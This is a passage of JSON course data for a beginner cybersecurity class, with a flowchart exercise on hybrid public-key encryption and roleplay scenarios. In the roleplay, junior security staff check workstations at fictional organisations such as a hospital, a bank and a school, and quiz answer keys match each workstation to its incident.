   "title": "Public Key Cryptography: Cybersecurity Algorithm",
   "algorithmIntro": "Omar must send Sara a confidential exam file over the internet. First he gets Sara's public key and checks her digital certificate with the Certificate Authority. If the certificate is not valid, the key may be fake, so Omar stops and does not send the file. If it is valid, the AES Key Generator creates a random session key, the file is encrypted with AES, and the AES key itself is locked with Sara's public key (hybrid encryption). A hacker who catches the package sees only gibberish. Sara uses her private key to unlock the AES key and decrypt the file. The Hash Checker then compares hashes: if they match, the file is safe to open; if not, the file was changed, so Sara rejects it and asks Omar to send it again.",
   "flowchartTitle": "Public Key Cryptography: Hybrid Encryption Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "The File is Ready>>1: Select Sender Laptop and place it after Start.>>2: Connect Start → Sender Laptop: Line Type: Arrow Connection Line>>3: Add text: Omar Prepares the Confidential File"
    },
    {
     "step": 3,
     "title": "Get the Public Key>>1: Select Certificate Authority and place it after Sender Laptop.>>2: Connect Sender Laptop → Certificate Authority: Line Type: Arrow Connection Line>>3: Add text: Get Sara Public Key and Certificate"
    },
    {
     "step": 4,
     "title": "Certificate Check (Decision)>>1: Select Decision/Diamond and place it after Certificate Authority.>>2: Connect Certificate Authority → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Is the Certificate Valid?"
    },
    {
     "step": 5,
     "title": "If NOT Valid>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Fake Key Warning - Do Not Send"
    },
    {
     "step": 6,
     "title": "If Valid>>1: Select AES Key Generator and place it after the decision — this is the YES path.>>2: Connect YES → AES Key Generator: Line Type: YES Connection Line>>3: Add text: Create a Random AES Session Key"
    },
    {
     "step": 7,
     "title": "Encrypt the File>>1: Select Process/Step and place it after AES Key Generator.>>2: Connect AES Key Generator → Process/Step: Line Type: Arrow Connection Line>>3: Add text: Encrypt the File With the AES Key"
    },
    {
     "step": 8,
     "title": "Lock the Session Key>>1: Select Public Key Lock and place it after Process/Step.>>2: Connect Process/Step → Public Key Lock: Line Type: Arrow Connection Line>>3: Add text: Encrypt the AES Key With Sara Public Key"
    },
    {
     "step": 9,
     "title": "Unlock and Decrypt>>1: Select Receiver Private Key and place it after Public Key Lock.>>2: Connect Public Key Lock → Receiver Private Key: Line Type: Arrow Connection Line>>3: Add text: Sara Unlocks the AES Key and Decrypts the File"
    },
    {
     "step": 10,
     "title": "Check the Hash>>1: Select Hash Checker and place it after Receiver Private Key.>>2: Connect Receiver Private Key → Hash Checker: Line Type: Arrow Connection Line>>3: Add text: Compare the File Hash"
    },
    {
     "step": 11,
     "title": "Integrity Check (Decision)>>1: Select Decision/Diamond and place it after Hash Checker.>>2: Connect Hash Checker → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Do the Hashes Match?"
    },
    {
     "step": 12,
     "title": "If NOT Matching>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: File Was Changed - Reject and Ask to Resend"
    },
    {
     "step": 13,
     "title": "If Matching>>1: Select Display/Screen and place it after the decision — this is the YES path.>>2: Connect YES → Display/Screen: Line Type: YES Connection Line>>3: Add text: File is Safe - Open and Read It"
    },
    {
     "step": 14,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Sender Laptop → Certificate Authority → Valid? → (Fake Key Warning) or (AES Key → Encrypt File → Public Key Lock → Private Key Unlock → Hash Checker → Match? → (Reject + Resend) or (Open File)) → End"
  }
 },
 "roleplay": {
  "simulation": {
   "id": "CYBER-ROLEPLAY-01",
   "title": "CYBERSECURITY CONTROL ROOM",
   "description": "Students perform cybersecurity tasks according to their assigned role.",
   "roles": [
    {
     "role_id": "JST-01",
     "role_name": "Junior Security Technician",
     "level": "Entry Level",
     "week_label": "WEEK 4",
     "org_theme": "hospital",
     "org_label": "HOSPITAL",
     "organization": "Riverside General Hospital",
     "main_responsibility": "Perform basic security checks, device checks, and security maintenance across hospital workstations.",
     "devices_objects_components": [
      "Security Alerts",
      "Hospital Computers",
      "Medical Device Network",
      "Network Map",
      "IAM Panel",
      "Security Tools",
      "Incident Notification",
      "Incident Report"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Reception PC",
       "Task": "INCIDENT NOTIFICATION ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - File Access Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Registration Workstation",
       "Task": "SECURITY ALERT STATUS CHECK",
       "problem": "Yes: Security incident reported on the computer - Active Security Alert.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Nurse Station PC",
       "Task": "NETWORK CONNECTION VERIFICATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Doctor Workstation",
       "Task": "COMPUTER SECURITY PROTECTION CHECK",
       "problem": "Yes: Security incident reported on the computer - Security Protection Disabled.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Emergency Room PC",
       "Task": "SECURITY THREAT SCAN",
       "problem": "Yes: Security incident reported on the computer - Suspicious File Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Pharmacy Workstation",
       "Task": "SECURITY SCAN RESULTS ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Malware Warning Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 7,
       "station_id": "ST-07",
       "Station Name": "Laboratory PC",
       "Task": "SERVER AVAILABILITY CHECK",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 8,
       "station_id": "ST-08",
       "Station Name": "Radiology Workstation",
       "Task": "USER ACCESS PERMISSION CHECK",
       "problem": "Yes: Security incident reported on the computer - Unnecessary User Access.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 9,
       "station_id": "ST-09",
       "Station Name": "ICU Workstation",
       "Task": "SECURITY CONFIGURATION REVIEW",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      },
      {
       "step": 10,
       "station_id": "ST-10",
       "Station Name": "OPD Workstation",
       "Task": "INCIDENT REPORT DOCUMENTATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at RIVERSIDE GENERAL HOSPITAL. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Junior Security Technician.",
      "match_pairs": [
       {
        "workstation": "Reception PC",
        "incident": "File Access Detected"
       },
       {
        "workstation": "Registration Workstation",
        "incident": "Active Security Alert"
       },
       {
        "workstation": "Nurse Station PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Doctor Workstation",
        "incident": "Security Protection Disabled"
       },
       {
        "workstation": "Emergency Room PC",
        "incident": "Suspicious File Detected"
       },
       {
        "workstation": "Pharmacy Workstation",
        "incident": "Malware Warning Detected"
       },
       {
        "workstation": "Laboratory PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Radiology Workstation",
        "incident": "Unnecessary User Access"
       },
       {
        "workstation": "ICU Workstation",
        "incident": "No Issue Found"
       },
       {
        "workstation": "OPD Workstation",
        "incident": "No Issue Found"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Riverside General Hospital."
     }
    },
    {
     "role_id": "JCA-01",
     "role_name": "Junior Cybersecurity Analyst",
     "level": "Junior Analyst",
     "week_label": "WEEK 5",
     "org_theme": "sales",
     "org_label": "SALES OFFICE",
     "organization": "Brightline Sales Office",
     "main_responsibility": "Monitor security alerts, investigate suspicious activity, and report security findings across the sales office network.",
     "devices_objects_components": [
      "Security Alerts",
      "SIEM Dashboard",
      "Email Inbox",
      "IAM Panel",
      "Employee Directory",
      "Network Map",
      "Office Computers",
      "Incident Report"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Front Desk PC",
       "Task": "SECURITY ALERT ACTIVITY ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Unusual Login Activity.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "HR Office PC",
       "Task": "SIEM SECURITY EVENT ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Multiple Failed Login Attempts.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Accounts PC",
       "Task": "USER LOGIN ACTIVITY ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Login from an Unusual Location.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Sales Rep Workstation",
       "Task": "EMPLOYEE ACCOUNT VERIFICATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Sales Manager PC",
       "Task": "PHISHING EMAIL ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "IT Support Workstation",
       "Task": "NETWORK CONNECTION ACTIVITY ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Unexpected Network Connection.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 7,
       "station_id": "ST-07",
       "Station Name": "Customer Support PC",
       "Task": "COMPUTER ACTIVITY INVESTIGATION",
       "problem": "Yes: Security incident reported on the computer - Suspicious Computer Activity.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 8,
       "station_id": "ST-08",
       "Station Name": "Security Desk Workstation",
       "Task": "RELATED SECURITY EVENT CORRELATION",
       "problem": "Yes: Security incident reported on the computer - Related Suspicious Events Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 9,
       "station_id": "ST-09",
       "Station Name": "Marketing Analyst Workstation",
       "Task": "SECURITY INCIDENT EVIDENCE REPORTING",
       "problem": "Yes: Security incident reported on the computer - Confirmed Security Incident.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      },
      {
       "step": 10,
       "station_id": "ST-10",
       "Station Name": "Employee Workstation",
       "Task": "SECURITY INCIDENT ESCALATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at BRIGHTLINE SALES OFFICE. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Junior Cybersecurity Analyst.",
      "match_pairs": [
       {
        "workstation": "Front Desk PC",
        "incident": "Unusual Login Activity"
       },
       {
        "workstation": "HR Office PC",
        "incident": "Multiple Failed Login Attempts"
       },
       {
        "workstation": "Accounts PC",
        "incident": "Login from an Unusual Location"
       },
       {
        "workstation": "Sales Rep Workstation",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Sales Manager PC",
        "incident": "Phishing Email Detected"
       },
       {
        "workstation": "IT Support Workstation",
        "incident": "Unexpected Network Connection"
       },
       {
        "workstation": "Customer Support PC",
        "incident": "Suspicious Computer Activity"
       },
       {
        "workstation": "Security Desk Workstation",
        "incident": "Related Suspicious Events Detected"
       },
       {
        "workstation": "Marketing Analyst Workstation",
        "incident": "Confirmed Security Incident"
       },
       {
        "workstation": "Employee Workstation",
        "incident": "No Issue Found"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Brightline Sales Office."
     }
    },
    {
     "role_id": "JST-02",
     "role_name": "Junior Security Technician",
     "level": "Entry Level",
     "week_label": "WEEK 6",
     "org_theme": "bank",
     "org_label": "BANK",
     "organization": "Metro Trust Bank",
     "main_responsibility": "Perform basic security checks, device checks, and security maintenance across bank branch workstations.",
     "devices_objects_components": [
      "Security Alerts",
      "Bank Computers",
      "ATM & Network Devices",
      "Network Map",
      "IAM Panel",
      "Security Tools",
      "Incident Notification",
      "Incident Report"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Teller PC",
       "Task": "INCIDENT NOTIFICATION ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - File Access Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Customer Service Desk PC",
       "Task": "SECURITY ALERT STATUS CHECK",
       "problem": "Yes: Security incident reported on the computer - Active Security Alert.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Loan Officer Workstation",
       "Task": "NETWORK CONNECTION VERIFICATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Bank Manager PC",
       "Task": "COMPUTER SECURITY PROTECTION CHECK",
       "problem": "Yes: Security incident reported on the computer - Security Protection Disabled.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Vault Security PC",
       "Task": "SECURITY THREAT SCAN",
       "problem": "Yes: Security incident reported on the computer - Suspicious File Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "IT Support Workstation",
       "Task": "SECURITY SCAN RESULTS ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Malware Warning Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 7,
       "station_id": "ST-07",
       "Station Name": "ATM Monitoring PC",
       "Task": "SERVER AVAILABILITY CHECK",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 8,
       "station_id": "ST-08",
       "Station Name": "Compliance Officer PC",
       "Task": "USER ACCESS PERMISSION CHECK",
       "problem": "Yes: Security incident reported on the computer - Unnecessary User Access.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 9,
       "station_id": "ST-09",
       "Station Name": "Fraud Investigation PC",
       "Task": "SECURITY CONFIGURATION REVIEW",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      },
      {
       "step": 10,
       "station_id": "ST-10",
       "Station Name": "Accounts Department PC",
       "Task": "INCIDENT REPORT DOCUMENTATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Security Technician I  E-ID: JST-002 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at METRO TRUST BANK. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Junior Security Technician.",
      "match_pairs": [
       {
        "workstation": "Teller PC",
        "incident": "File Access Detected"
       },
       {
        "workstation": "Customer Service Desk PC",
        "incident": "Active Security Alert"
       },
       {
        "workstation": "Loan Officer Workstation",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Bank Manager PC",
        "incident": "Security Protection Disabled"
       },
       {
        "workstation": "Vault Security PC",
        "incident": "Suspicious File Detected"
       },
       {
        "workstation": "IT Support Workstation",
        "incident": "Malware Warning Detected"
       },
       {
        "workstation": "ATM Monitoring PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Compliance Officer PC",
        "incident": "Unnecessary User Access"
       },
       {
        "workstation": "Fraud Investigation PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Accounts Department PC",
        "incident": "No Issue Found"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Metro Trust Bank."
     }
    },
    {
     "role_id": "JCA-02",
     "role_name": "Junior Cybersecurity Analyst",
     "level": "Junior Analyst",
     "week_label": "WEEK 7",
     "org_theme": "school",
     "org_label": "SCHOOL",
     "organization": "Lincoln Heights School",
     "main_responsibility": "Monitor security alerts, investigate suspicious activity, and report security findings across the school network.",
     "devices_objects_components": [
      "Security Alerts",
      "SIEM Dashboard",
      "Email Inbox",
      "IAM Panel",
      "Student & Staff Directory",
      "Network Map",
      "School Computers",
      "Incident Report"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Front Office PC",
       "Task": "SECURITY ALERT ACTIVITY ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Unusual Login Activity.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Admissions Desk PC",
       "Task": "SIEM SECURITY EVENT ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Multiple Failed Login Attempts.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Accounts Office PC",
       "Task": "USER LOGIN ACTIVITY ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Login from an Unusual Location.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Teacher Workstation",
       "Task": "EMPLOYEE ACCOUNT VERIFICATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Principal's Office PC",
       "Task": "PHISHING EMAIL ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "IT Support Workstation",
       "Task": "NETWORK CONNECTION ACTIVITY ANALYSIS",
       "problem": "Yes: Security incident reported on the computer - Unexpected Network Connection.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 7,
       "station_id": "ST-07",
       "Station Name": "Counselor PC",
       "Task": "COMPUTER ACTIVITY INVESTIGATION",
       "problem": "Yes: Security incident reported on the computer - Suspicious Computer Activity.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 8,
       "station_id": "ST-08",
       "Station Name": "Security Desk PC",
       "Task": "RELATED SECURITY EVENT CORRELATION",
       "problem": "Yes: Security incident reported on the computer - Related Suspicious Events Detected.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 9,
       "station_id": "ST-09",
       "Station Name": "Exam Cell PC",
       "Task": "SECURITY INCIDENT EVIDENCE REPORTING",
       "problem": "Yes: Security incident reported on the computer - Confirmed Security Incident.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      },
      {
       "step": 10,
       "station_id": "ST-10",
       "Station Name": "Student Records PC",
       "Task": "SECURITY INCIDENT ESCALATION",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Junior Cybersecurity Analyst I  E-ID: JCA-002 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at LINCOLN HEIGHTS SCHOOL. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Junior Cybersecurity Analyst.",
      "match_pairs": [
       {
        "workstation": "Front Office PC",
        "incident": "Unusual Login Activity"
       },
       {
        "workstation": "Admissions Desk PC",
        "incident": "Multiple Failed Login Attempts"
       },
       {
        "workstation": "Accounts Office PC",
        "incident": "Login from an Unusual Location"
       },
       {
        "workstation": "Teacher Workstation",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Principal's Office PC",
        "incident": "Phishing Email Detected"
       },
       {
        "workstation": "IT Support Workstation",
        "incident": "Unexpected Network Connection"
       },
       {
        "workstation": "Counselor PC",
        "incident": "Suspicious Computer Activity"
       },
       {
        "workstation": "Security Desk PC",
        "incident": "Related Suspicious Events Detected"
       },
       {
        "workstation": "Exam Cell PC",
        "incident": "Confirmed Security Incident"
       },
       {
        "workstation": "Student Records PC",
        "incident": "No Issue Found"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Lincoln Heights School."
     }
    },
    {
     "role_id": "SOT-01",
     "role_name": "Security Operations Trainee",
     "level": "Entry Level",
     "week_label": "OPEN",
     "org_theme": "logistics",
     "org_label": "LOGISTICS COMPANY",
     "organization": "Swift Route Logistics",
     "main_responsibility": "Watch the daily security checks across dispatch, warehouse and fleet computers and report anything unusual to the Cybersecurity Team.",
     "devices_objects_components": [
      "Dispatch Office PC",
      "Warehouse Scanner PC",
      "Driver Check-in PC",
      "Billing Desk PC",
      "Fleet Tracking PC",
      "Customs Documents PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Dispatch Office PC",
       "Task": "CHECK DISPATCH STAFF LOGIN ACTIVITY",
       "problem": "Yes: Security incident reported on the computer - Unusual Login Activity Outside Shift Hours.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Operations Trainee I  E-ID: SOT-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Warehouse Scanner PC",
       "Task": "REVIEW WAREHOUSE FILES FOR HIDDEN MACROS",
       "problem": "Yes: Security incident reported on the computer - Suspicious Macro File in the Stock Sheet.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Operations Trainee I  E-ID: SOT-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Driver Check-in PC",
       "Task": "VERIFY DRIVER ACCOUNT PERMISSIONS",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Operations Trainee I  E-ID: SOT-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Billing Desk PC",
       "Task": "INSPECT BILLING MAILBOX FOR FAKE INVOICES",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Pretending to Be a Customer Invoice.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Operations Trainee I  E-ID: SOT-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Fleet Tracking PC",
       "Task": "CHECK TRACKING SYSTEM NETWORK CONNECTIONS",
       "problem": "Yes: Security incident reported on the computer - Unknown Network Connection to a Foreign Server.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Operations Trainee I  E-ID: SOT-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Customs Documents PC",
       "Task": "CHECK WHO OPENED CUSTOMS DOCUMENTS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized User Access to Customs Files.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Security Operations Trainee I  E-ID: SOT-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at SWIFT ROUTE LOGISTICS. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Security Operations Trainee.",
      "match_pairs": [
       {
        "workstation": "Dispatch Office PC",
        "incident": "Unusual Login Activity Outside Shift Hours"
       },
       {
        "workstation": "Warehouse Scanner PC",
        "incident": "Suspicious Macro File in the Stock Sheet"
       },
       {
        "workstation": "Driver Check-in PC",
        "incident": "No Issue Found"
       },
       {
        "workstation": "Billing Desk PC",
        "incident": "Phishing Email Pretending to Be a Customer Invoice"
       },
       {
        "workstation": "Fleet Tracking PC",
        "incident": "Unknown Network Connection to a Foreign Server"
       },
       {
        "workstation": "Customs Documents PC",
        "incident": "Unauthorized User Access to Customs Files"
       }
      ],
      "short_answer_prompt": "Explain in brief your Cybersecurity role at Swift Route Logistics."
     }
    },
    {
     "role_id": "HDA-01",
     "role_name": "Help Desk Security Associate",
     "level": "Associate Level",
     "week_label": "OPEN",
     "org_theme": "university",
     "org_label": "UNIVERSITY",
     "organization": "Northbridge University",
     "main_responsibility": "Support students and staff with account problems, spot scam messages and unsafe software, and pass security issues to the Cybersecurity Team.",
     "devices_objects_components": [
      "Student Services PC",
      "Faculty Office PC",
      "Computer Lab PC",
      "Library Desk PC",
      "Research Office PC",
      "Registrar Desk PC"
     ],
     "steps": [
      {
       "step": 1,
       "station_id": "ST-01",
       "Station Name": "Student Services PC",
       "Task": "CHECK PASSWORD RESET REQUESTS",
       "problem": "Yes: Security incident reported on the computer - Multiple Failed Login Attempts.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Help Desk Security Associate I  E-ID: HDA-001 I"
      },
      {
       "step": 2,
       "station_id": "ST-02",
       "Station Name": "Faculty Office PC",
       "Task": "REVIEW STAFF MAILBOX FOR SCAMS",
       "problem": "Yes: Security incident reported on the computer - Phishing Email Asking for Staff Passwords.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Help Desk Security Associate I  E-ID: HDA-001 I"
      },
      {
       "step": 3,
       "station_id": "ST-03",
       "Station Name": "Computer Lab PC",
       "Task": "CHECK LAB COMPUTERS FOR UNKNOWN SOFTWARE",
       "problem": "Yes: Security incident reported on the computer - Unknown Software Installed on a Lab Computer.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Help Desk Security Associate I  E-ID: HDA-001 I"
      },
      {
       "step": 4,
       "station_id": "ST-04",
       "Station Name": "Library Desk PC",
       "Task": "VERIFY LIBRARY ACCOUNT PERMISSIONS",
       "problem": "No Issue Found.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Help Desk Security Associate I  E-ID: HDA-001 I"
      },
      {
       "step": 5,
       "station_id": "ST-05",
       "Station Name": "Research Office PC",
       "Task": "INSPECT RESEARCH FILE SHARING",
       "problem": "Yes: Security incident reported on the computer - Research Files Shared Without Permission.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Help Desk Security Associate I  E-ID: HDA-001 I"
      },
      {
       "step": 6,
       "station_id": "ST-06",
       "Station Name": "Registrar Desk PC",
       "Task": "CHECK WHO OPENED STUDENT RECORDS",
       "problem": "Yes: Security incident reported on the computer - Unauthorized User Access to Student Records.",
       "action": "Update Register and Send the details to Cybersecurity Team.",
       "Checked By": "I Help Desk Security Associate I  E-ID: HDA-001 I"
      }
     ],
     "test": {
      "role_prompt": "You have just performed a Cybersecurity Job Role at NORTHBRIDGE UNIVERSITY. Name the Cybersecurity Role.",
      "min_stations": 6,
      "station_prompt": "Enter at least 6 Workstation Names you checked as Help Desk Security Associate.",
      "match_pairs": [
